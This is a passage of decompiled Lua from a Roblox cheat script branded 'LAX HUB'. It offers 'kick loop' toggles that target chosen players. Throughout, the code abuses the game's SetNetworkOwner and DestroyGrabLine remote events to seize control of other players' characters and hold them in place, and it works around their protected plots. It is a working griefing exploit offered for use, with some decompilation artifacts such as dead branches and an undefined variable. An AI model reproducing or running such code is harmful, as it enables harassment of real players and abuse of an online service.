												cFrame2 = Character2.CFrame * CFrame.new(0, 19, 0) * CFrame.new(v1283, v1285, SpamPosZ or 0)
											else
												cFrame2 = nil
											end

											HumanoidRootPart.CFrame = cFrame2
										end
									end)

									if t2.value171 then
										task.wait(2)
									end

									v_u_1335.value4[p82] = task.spawn(function()
										while true do
											local value172 = t2.value172

											if value172 then
												value172 = Character

												if value172 then
													value172 = Character.Parent

													if value172 then
														value172 = HumanoidRootPart

														if value172 then
															value172 = HumanoidRootPart.Parent and Humanoid

															if value172 then
																value172 = Humanoid.Health > 0
															end
														end
													end
												end
											end

											if not value172 then
												return
											end

											local value171 = Torso

											if value171 then
												value171 = t2.value171
											end

											if value171 then
												Torso.Anchored = false
											end

											task.wait()
										end
									end)

									local v1290 = connection

									while t2.value172 do
										if not Character.Parent or (not HumanoidRootPart.Parent or Humanoid.Health <= 0) then
											if v_u_1335.value3[p82] then
												v_u_1335.value3[p82]:Disconnect()
												v_u_1335.value3[p82] = nil
											end

											if v1290 then
												v1290:Disconnect()
												connection = nil
												v1290 = connection
											end

											if v_u_1335.value4[p82] then
												task.cancel(v_u_1335.value4[p82])
												v_u_1335.value4[p82] = nil
											end

											if v_u_1335.value5[p82] then
												v_u_1335.value5[p82]:Destroy()
												v_u_1335.value5[p82] = nil
											end

											if Torso then
												Torso.Anchored = false
											end

											local Character3 = t2.value166.Character

											if Character3 then
												Character3 = Character3:FindFirstChild("HumanoidRootPart")
											end

											local v1292

											if Character3 then
												v1292 = v_u_1335.value6[p82]
											else
												v1292 = Character3
											end

											if v1292 then
												Character3.CFrame = v_u_1335.value6[p82]
											end

											break
										end

										local Character3 = t2.value166.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local Parent

										if Character3 then
											if HumanoidRootPart then
												Parent = HumanoidRootPart.Parent
											else
												Parent = HumanoidRootPart
											end
										else
											Parent = Character3
										end

										local v1295

										if Parent then
											if v1264 and not v1263 or not v1263.Parent then
												v1264 = false
												v1263 = nil
											end

											if v1264 then
												v1295 = v1263
											else
												v1295 = t2.value177(HumanoidRootPart)

												if v1295 then
													n9 = 0
													v1264 = true
													huge = math.huge
												else
													v1295 = v1263
												end
											end

											if n10 > 0 then
												n10 = n10 - 1
											end

											local Parent2

											if v1264 then
												if v1295 then
													Parent2 = v1295.Parent
												else
													Parent2 = v1295
												end
											else
												Parent2 = v1264
											end

											if Parent2 then
												local Magnitude = (Character3.Position - v1295.CFrame.Position).Magnitude
												local Magnitude2 = (HumanoidRootPart.Position - v1295.CFrame.Position).Magnitude

												n9 = n10 > 0 and 0 or (huge - Magnitude2 > t2.value175.ApproachThreshold and 0 or n9 + 1)

												local v1299 = Magnitude > 25

												if v1299 then
													v1299 = not v1262

													if v1299 then
														v1299 = n10 <= 0
													end
												end

												local v1300

												if v1299 then
													v1300 = true

													local CFrame_ = Character3.CFrame

													Character3.CFrame = v1295.CFrame

													local now = tick()

													while tick() - now < t2.value175.RecoverTime and t2.value172 do
														Character3.CFrame = v1295.CFrame
														t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)
														t2.value165.Heartbeat:Wait()
													end

													Character3.CFrame = CFrame_
													v1300 = false
													n10 = t2.value175.RecoverCooldown
													v1262 = v1300
													n9 = 0
													huge = math.huge
												else
													huge = Magnitude2
												end

												local v1303 = Magnitude <= 25

												if v1303 then
													v1303 = t2.value175.SyncThreshold < Magnitude2 and t2.value175.StuckCheckFrames <= n9 and not v1262

													if v1303 then
														v1303 = n10 <= 0
													end
												end

												if v1303 then
													v1300 = true

													local CFrame_ = Character3.CFrame

													Character3.CFrame = v1295.CFrame

													local now = tick()

													while tick() - now < t2.value175.RecoverTime and t2.value172 do
														Character3.CFrame = v1295.CFrame
														t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)
														t2.value165.Heartbeat:Wait()
													end

													Character3.CFrame = CFrame_
													v1300 = false
													n10 = t2.value175.RecoverCooldown
													huge = math.huge
													v1262 = v1300
													n9 = 0
												end
											end
										else
											v1295 = v1263
										end

										task.wait(0.01)
										v1263 = v1295
									end

									if v_u_1335.value3[p82] then
										v_u_1335.value3[p82]:Disconnect()
										v_u_1335.value3[p82] = nil
									end

									if v1290 then
										v1290:Disconnect()
										connection = nil
									end

									if v_u_1335.value4[p82] then
										task.cancel(v_u_1335.value4[p82])
										v_u_1335.value4[p82] = nil
									end

									if v_u_1335.value5[p82] then
										v_u_1335.value5[p82]:Destroy()
										v_u_1335.value5[p82] = nil
									end

									if Torso then
										Torso.Anchored = false
									end

									local Character3 = t2.value166.Character

									if Character3 then
										Character3 = Character3:FindFirstChild("HumanoidRootPart")
									end

									local v1307

									if Character3 then
										v1307 = v_u_1335.value6[p82]
									else
										v1307 = Character3
									end

									if v1307 then
										Character3.CFrame = v_u_1335.value6[p82]
									end
								end

								if v_u_1335.value6[p82] then
									v_u_1335.value6[p82] = nil
								end

								task.wait(0.5)
							else
								task.wait(0.5)
							end
						else
							task.wait(0.5)
						end
					else
						task.wait(0.5)
					end
				else
					task.wait(0.5)
				end
			end

			v_u_1335.value2[p82] = nil
			v_u_1335.value3[p82] = nil

			if v_u_1335.value4[p82] then
				task.cancel(v_u_1335.value4[p82])
				v_u_1335.value4[p82] = nil
			end

			if v_u_1335.value5[p82] then
				v_u_1335.value5[p82]:Destroy()
				v_u_1335.value5[p82] = nil
			end

			if v_u_1335.value6[p82] then
				v_u_1335.value6[p82] = nil
			end

			local Torso = p82.Character and p82.Character:FindFirstChild("Torso")

			if not Torso then
				return
			end

			Torso.Anchored = false
		end
	}

	task.spawn(function()
		while t2.value172 do
			local t39 = {}

			if t2.value169 then
				for _, v in pairs(t2.value169) do
					table.insert(t39, v)
				end
			end

			if t2.value170 then
				for _, v in pairs(t2.value170) do
					table.insert(t39, v)
				end
			end

			local v1314, v1315, v1316 = ipairs(t39)

			while true do
				local v1317

				v1316, v1317 = v1314(v1315, v1316)

				if not v1316 then
					break
				end

				local v1318 = game.Players:FindFirstChild(v1317)

				if v1318 and v1318 ~= t2.value166 and not (t2.value168:FindFirstChild(v1317) or t2.value167:FindFirstChild(v1317) or t38.value2[v1318]) then
					t38.value2[v1318] = true

					if not t38.value1[v1318] then
						t38.value1[v1318] = task.spawn(function()
							pcall(function()
								t38.value7(v1318)
							end)
							t38.value1[v1318] = nil
							t38.value2[v1318] = nil

							if t38.value3[v1318] then
								local v1319 = v1318

								t38.value3[v1319]:Disconnect()
								t38.value3[v1318] = nil
							end

							if t38.value4[v1318] then
								task.cancel(t38.value4[v1318])
								t38.value4[v1318] = nil
							end

							if t38.value5[v1318] then
								local v1320 = v1318

								t38.value5[v1320]:Destroy()
								t38.value5[v1318] = nil
							end

							if t38.value6[v1318] then
								t38.value6[v1318] = nil
							end

							t2.value173[v1318] = nil

							local Torso = v1318.Character and v1318.Character:FindFirstChild("Torso")

							if not Torso then
								return
							end

							Torso.Anchored = false
						end)
					end
				end
			end

			for k, v in pairs(t38.value1) do
				if not k.Parent then
					task.cancel(v)
					t38.value1[k] = nil
					t38.value2[k] = nil

					if t38.value3[k] then
						t38.value3[k]:Disconnect()
						t38.value3[k] = nil
					end

					if t38.value4[k] then
						task.cancel(t38.value4[k])
						t38.value4[k] = nil
					end

					if t38.value5[k] then
						t38.value5[k]:Destroy()
						t38.value5[k] = nil
					end

					if t38.value6[k] then
						t38.value6[k] = nil
					end

					t2.value173[k] = nil

					if k.Character then
						local Torso = k.Character:FindFirstChild("Torso")

						if Torso then
							Torso.Anchored = false
						end
					end
				end
			end

			task.wait(0.5)
		end

		local v1325, v1326, v1327 = pairs(t38.value4)

		while true do
			local v1328

			v1327, v1328 = v1325(v1326, v1327)

			if not v1327 then
				break
			end

			if v1328 then
				task.cancel(v1328)
			end
		end

		local v1329, v1330, v1331 = pairs(t38.value1)

		while true do
			local v1332

			v1331, v1332 = v1329(v1330, v1331)

			if not v1331 then
				break
			end

			task.cancel(v1332)
		end

		local v1333, v1334, v1335 = pairs(t38.value3)

		while true do
			local v1336

			v1335, v1336 = v1333(v1334, v1335)

			if not v1335 then
				break
			end

			if v1336 then
				v1336:Disconnect()
			end
		end

		for _, v in pairs(t38.value5) do
			if v then
				v:Destroy()
			end
		end

		t38.value5 = {}

		local v1339, v1340, v1341 = pairs(t38.value6)

		while true do
			local v1342

			v1341, v1342 = v1339(v1340, v1341)

			if not v1341 then
				break
			end

			local Character = t2.value166.Character

			if Character then
				Character = Character:FindFirstChild("HumanoidRootPart")
			end

			if Character and v1342 then
				Character.CFrame = v1342
			end
		end

		t38.value6 = {}

		local ipairs_ = ipairs
		local Players2 = game.Players

		for _, player in ipairs_(Players2.GetPlayers(Players2)) do
			if player.Character then
				local Torso = player.Character:FindFirstChild("Torso")

				if Torso then
					Torso.Anchored = false
				end
			end
		end

		t38.value1 = {}
		t38.value3 = {}
		t38.value4 = {}
		t2.value173 = {}
	end)
end

t1.value1:AddToggle("LoopKickV1", {
	Text = "Kick Loop VI(Regular)",
	Default = false,
	Tooltip = "It is a standard kick loop."
})
t2.value8.LoopKickV1:OnChanged(function()
	local Value = t2.value8.LoopKickV1.Value
	local v1350

	if Value then
		v1350 = not t2.value11()
	else
		v1350 = Value
	end

	if v1350 then
		t2.value8.LoopKickV1:SetValue(false)
		t2.value1:Notify({
			Title = "LAX HUB",
			Description = "This is Premium!",
			Time = 3
		})

		return
	end

	local v1351

	if Value then
		v1351 = not t2.value55.Target
	else
		v1351 = Value
	end

	if v1351 then
		t2.value8.LoopKickV1:SetValue(false)
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "First Select Target!",
			Time = 2
		})

		return
	end

	t2.value172 = Value

	if not t2.value172 then
		table.clear(t2.value170)
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "Loop kick VI OFF",
			Time = 1
		})

		return
	end

	table.clear(t2.value170)

	if not t2.value55.Target then
		task.spawn(t2.value178)
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "Loop kick VI ON",
			Time = 1
		})

		return
	end

	local value170 = t2.value170
	local Name2 = t2.value55.Target.Name

	table.insert(value170, Name2)
	task.spawn(t2.value178)
	t2.value1:Notify({
		Title = "Player Functions",
		Description = "Loop kick VI ON",
		Time = 1
	})
end)
t1.value1:AddToggle("LoopKick", {
	Text = "Kick Loop VII(Slient)",
	Default = false,
	Tooltip = "To use this at 100%, your ping needs to be good."
})

local LoopKick = t2.value8.LoopKick

function t1.value3()
	local Value = t2.value8.LoopKick.Value

	if Value then
		Value = not t2.value11()
	end

	if Value then
		t2.value8.LoopKick:SetValue(false)
		t2.value1:Notify({
			Title = "LAX HUB",
			Description = "This is Premium!",
			Time = 0.5
		})

		return
	end

	local Value2 = t2.value8.LoopKick.Value

	if not Value2 then
		if Value2 then
			t2.value8.LoopKick:SetValue(false)
			t2.value1:Notify({
				Title = "Player Functions",
				Description = "First Select Target!",
				Time = 2
			})
		else
			t2.value158.Looping = t2.value8.LoopKick.Value

			if t2.value158.Looping then
				task.spawn(t2.value163)
				t2.value1:Notify({
					Title = "Player Functions",
					Description = "Loop kick ON",
					Time = 1
				})

				return
			else
				t2.value1:Notify({
					Title = "Player Functions",
					Description = "Loop kick OFF",
					Time = 1
				})

				return
			end
		end

		return
	end

	Value2 = not t2.value55.Target

	if Value2 then
		t2.value8.LoopKick:SetValue(false)
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "First Select Target!",
			Time = 2
		})
	else
		t2.value158.Looping = t2.value8.LoopKick.Value

		if t2.value158.Looping then
			task.spawn(t2.value163)
			t2.value1:Notify({
				Title = "Player Functions",
				Description = "Loop kick ON",
				Time = 1
			})

			return
		else
			t2.value1:Notify({
				Title = "Player Functions",
				Description = "Loop kick OFF",
				Time = 1
			})

			return
		end
	end
end

LoopKick:OnChanged(t1.value3)

local Players2 = game:GetService("Players")

t1.value3 = game:GetService("ReplicatedStorage")
t2.value179 = t1.value3
t1.value3 = game:GetService("RunService")
t2.value180 = t1.value3
t1.value3 = Players2.LocalPlayer
t2.value181 = t1.value3
t1.value3 = workspace

local Name2 = t2.value181.Name

t2.value182 = t1.value3:WaitForChild(Name2 .. "SpawnedInToys")

local PlotItems = workspace:WaitForChild("PlotItems")

t2.value183 = PlotItems.WaitForChild(PlotItems, "PlayersInPlots")
t2.value184 = {}
t2.value185 = {}
t2.value186 = false
Vector3.new(0, 20, 0)
t2.value187 = false
t2.value188 = {}
t2.value189 = {}

function t1.value3(p83)
	local Character = p83.Character
	local Torso = Character:FindFirstChild("Torso")
	local Character2 = t2.value181.Character

	if Character2 then
		Character2 = Character2:FindFirstChild("HumanoidRootPart")
	end

	local networkPing, v1364

	if Character then
	elseif Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v1364 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v1364) * Torso.CFrame.Rotation

		return true
	else
		return false
	end

	Character = Torso and Character2

	if Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v1364 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v1364) * Torso.CFrame.Rotation

		return true
	else
		return false
	end
end

t2.value190 = {
	FetchTime = 0.5,
	RecoverTime = 0.3,
	SyncThreshold = 10,
	StuckCheckFrames = 60,
	ApproachThreshold = 0.5,
	RecoverCooldown = 120
}
t2.value191 = t1.value3

function t2.value192(p84)
	if p84 then
		local Character = p84.Character

		if Character then
			return Character, Character:FindFirstChild("HumanoidRootPart"), Character:FindFirstChild("Head")
		else
			return nil
		end
	else
		return nil
	end
end
function t2.value193(p85)
	local Position = p85.CFrame.Position
	local ipairs_ = ipairs
	local workspace_2 = workspace

	for _, child in ipairs_(workspace_2.GetChildren(workspace_2)) do
		local isBasePart

		if child.Name == "PlayerCharacterLocationDetector" then
			isBasePart = child:IsA("BasePart")
		else
			isBasePart = false
		end

		if isBasePart and (Position - child.CFrame.Position).Magnitude < 1 then
			return child
		end
	end

	return nil
end
function t2.value194()
	local t40 = {
		value1 = {},
		value2 = {},
		value3 = {},
		value4 = {},
		value5 = {},
		value6 = {},
		value7 = function(p86)
			if not p86 then
				return
			end

			while true do
				if not t2.value187 then
					return
				end

				if not p86.Parent then
					break
				end

				local Character = p86.Character
				local v1374 = Character

				while t2.value187 and not Character or not Character:FindFirstChild("Humanoid") do
					if not p86.Parent then
						return
					end

					task.wait(0.5)
					Character = p86.Character
					v1374 = Character
				end

				local Humanoid

				if Character then
					Humanoid = Character:FindFirstChild("Humanoid")
				end

				if Humanoid then
					if not v_u_1464.value6[p86] then
						local Character2 = t2.value181.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						if Character2 then
							v_u_1464.value6[p86] = Character2.CFrame
						end
					end

					while true do
						local value187 = t2.value187 and Humanoid

						if value187 then
							value187 = Humanoid.Health <= 0
						end

						if not value187 then
							break
						end

						if not p86.Parent then
							return
						end

						if v_u_1464.value5[p86] then
							v_u_1464.value5[p86]:Destroy()
							v_u_1464.value5[p86] = nil
						end

						local Character2 = t2.value181.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						local v1379

						if Character2 then
							v1379 = v_u_1464.value6[p86]
						else
							v1379 = Character2
						end

						if v1379 then
							Character2.CFrame = v_u_1464.value6[p86]
						end

						if v_u_1464.value3[p86] then
							v_u_1464.value3[p86]:Disconnect()
							v_u_1464.value3[p86] = nil
						end

						if v_u_1464.value4[p86] then
							task.cancel(v_u_1464.value4[p86])
							v_u_1464.value4[p86] = nil
						end

						task.wait(0.5)
						Character = p86.Character

						if Character then
							Humanoid = Character:FindFirstChild("Humanoid")
						end
					end

					local _, v1381, v1382 = t2.value192(p86)

					if v1381 and v1382 then
						local Character2 = t2.value181.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						if Character2 then
							local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
							local Torso = Character:FindFirstChild("Torso")

							if HumanoidRootPart then
								local v1386 = (Character2.Position - HumanoidRootPart.Position).Magnitude <= 20
								local v1387 = not v1386
								local u1388 = nil
								local v1389

								if v1386 then
									v1389 = false
								else
									task.spawn(function()
										while true do
											local value187 = v1387

											if value187 then
												value187 = t2.value187
											end

											if not (value187 and p86.Parent) then
												return
											end

											local v1391, v1392 = t2.value191(p86)

											if v1391 and v1392 then
												u1388 = v1392
											end

											task.wait()
										end
									end)
									v1389 = false
								end

								while t2.value187 do
									if not Character.Parent or (not Humanoid or Humanoid.Health <= 0) then
										v1389 = true

										local Character3 = t2.value181.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											local v1394 = v_u_1464.value6[p86]
										end

										if v1418 then
											Character3.CFrame = v_u_1464.value6[p86]
										end

										break
									end

									t2.value179.GrabEvents.SetNetworkOwner:FireServer(v1382, v1382.CFrame)

									local PartOwner = v1382:FindFirstChild("PartOwner")
									local isStringValue = PartOwner and PartOwner:IsA("StringValue")

									if isStringValue then
										isStringValue = PartOwner.Value == t2.value181.Name
									end

									if isStringValue then
										break
									end

									task.wait(0.05)
								end

								if not v1389 then
									if u1388 then
										local Character3 = t2.value181.Character

										if Character3 then
											Character3 = t2.value181.Character:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											t2.value181.Character.HumanoidRootPart.CFrame = u1388
										end
									elseif v_u_1464.value6[p86] then
										local _ = v_u_1464.value6[p86]
										local v1399 = v_u_1464.value6[p86]
										local Character3 = t2.value181.Character

										if Character3 then
											Character3 = t2.value181.Character:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											t2.value181.Character.HumanoidRootPart.CFrame = v1399
										end
									end

									if v_u_1464.value4[p86] then
										task.cancel(v_u_1464.value4[p86])
										v_u_1464.value4[p86] = nil
									end

									if not v_u_1464.value5[p86] then
										local StringValue = Instance.new("StringValue")

										StringValue.Name = "OwnerKickRagdoll"
										StringValue.Parent = v1382
										v_u_1464.value5[p86] = StringValue
									end

									if v_u_1464.value3[p86] then
										v_u_1464.value3[p86]:Disconnect()
										v_u_1464.value3[p86] = nil
									end

									local huge = math.huge
									local n12 = 0
									local n13 = 0
									local v1405 = false
									local v1406 = t2.value193(HumanoidRootPart)
									local v1407

									if v1406 then
										v1407 = true
									else
										v1407 = false
										v1406 = nil
									end

									local n14 = 0
									local value3 = v_u_1464.value3
									local Heartbeat = t2.value180.Heartbeat

									value3[p86] = Heartbeat.Connect(Heartbeat, function()
										n14 = n14 + 1

										if not t2.value187 or (not Character or (not Character.Parent or (not HumanoidRootPart or (not (HumanoidRootPart.Parent and Humanoid) or Humanoid.Health <= 0)))) then
										elseif v1405 then
											return
										else
											local v1411 = n14 % 3

											if v1411 == 1 then
												t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value179.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
											elseif v1411 == 2 then
												t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value179.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
												t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, unpack_({ CFrame.lookAt(Character2.Position, HumanoidRootPart.Position) }))
												t2.value179.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
											else
												t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value179.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
												t2.value179.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
											end

											local cFrame2

											if t2.value187 then
												local Value = t2.value7.SpamPosX and t2.value7.SpamPosX.Value or 0
												local SpamPosY = t2.value7.SpamPosY

												if SpamPosY then
													SpamPosY = t2.value7.SpamPosY.Value
												end

												local v1415 = SpamPosY or 0
												local Value2 = t2.value7.SpamPosZ and t2.value7.SpamPosZ.Value or 0

												cFrame2 = Character2.CFrame * CFrame.new(0, 18, 0) * CFrame.new(Value, v1415, Value2)
											else
												cFrame2 = nil
											end

											HumanoidRootPart.CFrame = cFrame2

											return
										end

										if v_u_1464.value3[p86] then
											local v1417 = p86

											v_u_1464.value3[v1417]:Disconnect()
											v_u_1464.value3[p86] = nil
											t2.value188[p86] = nil
										end

										if v_u_1464.value4[p86] then
											task.cancel(v_u_1464.value4[p86])
											v_u_1464.value4[p86] = nil
										end

										if v_u_1464.value5[p86] then
											local v1419 = p86

											v_u_1464.value5[v1419]:Destroy()
											v_u_1464.value5[p86] = nil
										end

										if Torso then
											Torso.Anchored = false
										end

										local Character3 = t2.value181.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local v1420

										if Character3 then
											v1420 = v_u_1464.value6[p86]
										else
											v1420 = Character3
										end

										if not v1420 then
											return
										end

										Character3.CFrame = v_u_1464.value6[p86]
									end)

									if t2.value186 then
										task.wait(2)
									end

									v_u_1464.value4[p86] = task.spawn(function()
										while true do
											local value187 = t2.value187

											if value187 then
												value187 = Character

												if value187 then
													value187 = Character.Parent

													if value187 then
														value187 = HumanoidRootPart

														if value187 then
															value187 = HumanoidRootPart.Parent and Humanoid

															if value187 then
																value187 = Humanoid.Health > 0
															end
														end
													end
												end
											end

											if not value187 then
												return
											end

											local value186 = Torso

											if value186 then
												value186 = t2.value186
											end

											if value186 then
												Torso.Anchored = false
											end

											task.wait()
										end
									end)

									while t2.value187 do
										if not Character.Parent or (not HumanoidRootPart.Parent or Humanoid.Health <= 0) then
											if v_u_1464.value3[p86] then
												v_u_1464.value3[p86]:Disconnect()
												v_u_1464.value3[p86] = nil
											end

											if v_u_1464.value4[p86] then
												task.cancel(v_u_1464.value4[p86])
												v_u_1464.value4[p86] = nil
											end

											if v_u_1464.value5[p86] then
												v_u_1464.value5[p86]:Destroy()
												v_u_1464.value5[p86] = nil
											end

											if Torso then
												Torso.Anchored = false
											end

											local Character3 = t2.value181.Character

											if Character3 then
												Character3 = Character3:FindFirstChild("HumanoidRootPart")
											end

											local v1424

											if Character3 then
												v1424 = v_u_1464.value6[p86]
											else
												v1424 = Character3
											end

											if v1424 then
												Character3.CFrame = v_u_1464.value6[p86]
											end

											break
										end

										local Character3 = t2.value181.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local Parent

										if Character3 then
											if HumanoidRootPart then
												Parent = HumanoidRootPart.Parent
											else
												Parent = HumanoidRootPart
											end
										else
											Parent = Character3
										end

										local v1427

										if Parent then
											if v1407 and not v1406 or not v1406.Parent then
												v1407 = false
												v1406 = nil
											end

											if v1407 then
												v1427 = v1406
											else
												v1427 = t2.value193(HumanoidRootPart)

												if v1427 then
													huge = math.huge
													n12 = 0
													v1407 = true
												else
													v1427 = v1406
												end
											end

											if n13 > 0 then
												n13 = n13 - 1
											end

											local Parent2

											if v1407 then
												if v1427 then
													Parent2 = v1427.Parent
												else
													Parent2 = v1427
												end
											else
												Parent2 = v1407
											end

											if Parent2 then
												local Magnitude = (Character3.Position - v1427.CFrame.Position).Magnitude
												local Magnitude2 = (HumanoidRootPart.Position - v1427.CFrame.Position).Magnitude

												n12 = n13 > 0 and 0 or (huge - Magnitude2 > t2.value190.ApproachThreshold and 0 or n12 + 1)

												local v1431 = Magnitude > 25 and not v1405

												if v1431 then
													v1431 = n13 <= 0
												end

												local v1432

												if v1431 then
													v1432 = true

													local CFrame_ = Character3.CFrame

													Character3.CFrame = v1427.CFrame

													local now = tick()

													while tick() - now < t2.value190.RecoverTime and t2.value187 do
														Character3.CFrame = v1427.CFrame
														t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)
														t2.value180.Heartbeat:Wait()
													end

													Character3.CFrame = CFrame_
													v1432 = false
													n13 = t2.value190.RecoverCooldown
													huge = math.huge
													v1405 = v1432
													n12 = 0
												else
													huge = Magnitude2
												end

												local v1435 = Magnitude <= 25

												if v1435 then
													v1435 = t2.value190.SyncThreshold < Magnitude2 and t2.value190.StuckCheckFrames <= n12 and not v1405

													if v1435 then
														v1435 = n13 <= 0
													end
												end

												if v1435 then
													v1432 = true

													local CFrame_ = Character3.CFrame

													Character3.CFrame = v1427.CFrame

													local now = tick()

													while tick() - now < t2.value190.RecoverTime and t2.value187 do
														Character3.CFrame = v1427.CFrame
														t2.value179.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)
														t2.value180.Heartbeat:Wait()
													end

													Character3.CFrame = CFrame_
													v1432 = false
													n13 = t2.value190.RecoverCooldown
													huge = math.huge
													v1405 = v1432
													n12 = 0
												end
											end
										else
											v1427 = v1406
										end

										task.wait(0.01)
										v1406 = v1427
									end

									if v_u_1464.value3[p86] then
										v_u_1464.value3[p86]:Disconnect()
										v_u_1464.value3[p86] = nil
									end

									if v_u_1464.value4[p86] then
										task.cancel(v_u_1464.value4[p86])
										v_u_1464.value4[p86] = nil
									end

									if v_u_1464.value5[p86] then
										v_u_1464.value5[p86]:Destroy()
										v_u_1464.value5[p86] = nil
									end

									if Torso then
										Torso.Anchored = false
									end

									local Character3 = t2.value181.Character

									if Character3 then
										Character3 = Character3:FindFirstChild("HumanoidRootPart")
									end

									local v1439

									if Character3 then
										v1439 = v_u_1464.value6[p86]
									else
										v1439 = Character3
									end

									if v1439 then
										Character3.CFrame = v_u_1464.value6[p86]
									end
								end

								if v_u_1464.value6[p86] then
									v_u_1464.value6[p86] = nil
								end

								task.wait(0.5)
							else
								task.wait(0.5)
							end
						else
							task.wait(0.5)
						end
					else
						task.wait(0.5)
					end
				else
					task.wait(0.5)
				end
			end

			v_u_1464.value2[p86] = nil
			v_u_1464.value3[p86] = nil

			if v_u_1464.value4[p86] then
				task.cancel(v_u_1464.value4[p86])
				v_u_1464.value4[p86] = nil
			end

			if v_u_1464.value5[p86] then
				v_u_1464.value5[p86]:Destroy()
				v_u_1464.value5[p86] = nil
			end

			if v_u_1464.value6[p86] then
				v_u_1464.value6[p86] = nil
			end

			local Torso = p86.Character and p86.Character:FindFirstChild("Torso")

			if not Torso then
				return
			end

			Torso.Anchored = false
		end
	}

	task.spawn(function()
		while t2.value187 do
			local t41 = {}

			if t2.value184 then
				for _, v in pairs(t2.value184) do
					table.insert(t41, v)
				end
			end

			if t2.value185 then
				for _, v in pairs(t2.value185) do
					table.insert(t41, v)
				end
			end

			local v1446, v1447, v1448 = ipairs(t41)

			while true do
				local v1449

				v1448, v1449 = v1446(v1447, v1448)

				if not v1448 then
					break
				end

				local v1450 = game.Players:FindFirstChild(v1449)

				if v1450 and v1450 ~= t2.value181 and not (t2.value183:FindFirstChild(v1449) or t2.value182:FindFirstChild(v1449) or t40.value2[v1450]) then
					t40.value2[v1450] = true

					if not t40.value1[v1450] then
						t40.value1[v1450] = task.spawn(function()
							local function v1451()
								t40.value7(v1450)
							end

							pcall(v1451)
							t40.value1[v1450] = nil
							t40.value2[v1450] = nil

							if t40.value3[v1450] then
								local v1452 = v1450

								t40.value3[v1452]:Disconnect()
								t40.value3[v1450] = nil
							end

							if t40.value4[v1450] then
								task.cancel(t40.value4[v1450])
								t40.value4[v1450] = nil
							end

							if t40.value5[v1450] then
								local v1453 = v1450

								t40.value5[v1453]:Destroy()
								t40.value5[v1450] = nil
							end

							if t40.value6[v1450] then
								t40.value6[v1450] = nil
							end

							t2.value188[v1450] = nil

							local Torso = v1450.Character and v1450.Character:FindFirstChild("Torso")

							if not Torso then
								return
							end

							Torso.Anchored = false
						end)
					end
				end
			end

			for k, v in pairs(t40.value1) do
				if not k.Parent then
					task.cancel(v)
					t40.value1[k] = nil
					t40.value2[k] = nil

					if t40.value3[k] then
						t40.value3[k]:Disconnect()
						t40.value3[k] = nil
					end

					if t40.value4[k] then
						task.cancel(t40.value4[k])
						t40.value4[k] = nil
					end

					if t40.value5[k] then
						t40.value5[k]:Destroy()
						t40.value5[k] = nil
					end

					if t40.value6[k] then
						t40.value6[k] = nil
					end

					t2.value188[k] = nil

					if k.Character then
						local Torso = k.Character:FindFirstChild("Torso")

						if Torso then
							Torso.Anchored = false
						end
					end
				end
			end

			task.wait(0.5)
		end

		local v1458, v1459, v1460 = pairs(t40.value4)

		while true do
			local v1461

			v1460, v1461 = v1458(v1459, v1460)

			if not v1460 then
				break
			end

			if v1461 then
				task.cancel(v1461)
			end
		end

		local v1462, v1463, v1464 = pairs(t40.value1)

		while true do
			local v1465

			v1464, v1465 = v1462(v1463, v1464)

			if not v1464 then
				break
			end

			task.cancel(v1465)
		end

		local v1466, v1467, v1468 = pairs(t40.value3)

		while true do
			local v1469

			v1468, v1469 = v1466(v1467, v1468)

			if not v1468 then
				break
			end

			if v1469 then
				v1469:Disconnect()
			end
		end

		for _, v in pairs(t40.value5) do
			if v then
				v:Destroy()
			end
		end

		t40.value5 = {}

		local v1472, v1473, v1474 = pairs(t40.value6)

		while true do
			local v1475

			v1474, v1475 = v1472(v1473, v1474)

			if not v1474 then
				break
			end

			local Character = t2.value181.Character

			if Character then
				Character = Character:FindFirstChild("HumanoidRootPart")
			end

			if Character and v1475 then
				Character.CFrame = v1475
			end
		end

		t40.value6 = {}

		local ipairs_ = ipairs
		local Players3 = game.Players

		for _, player in ipairs_(Players3.GetPlayers(Players3)) do
			if player.Character then
				local Torso = player.Character:FindFirstChild("Torso")

				if Torso then
					Torso.Anchored = false
				end
			end
		end

		t40.value1 = {}
		t40.value3 = {}
		t40.value4 = {}
		t2.value188 = {}
	end)
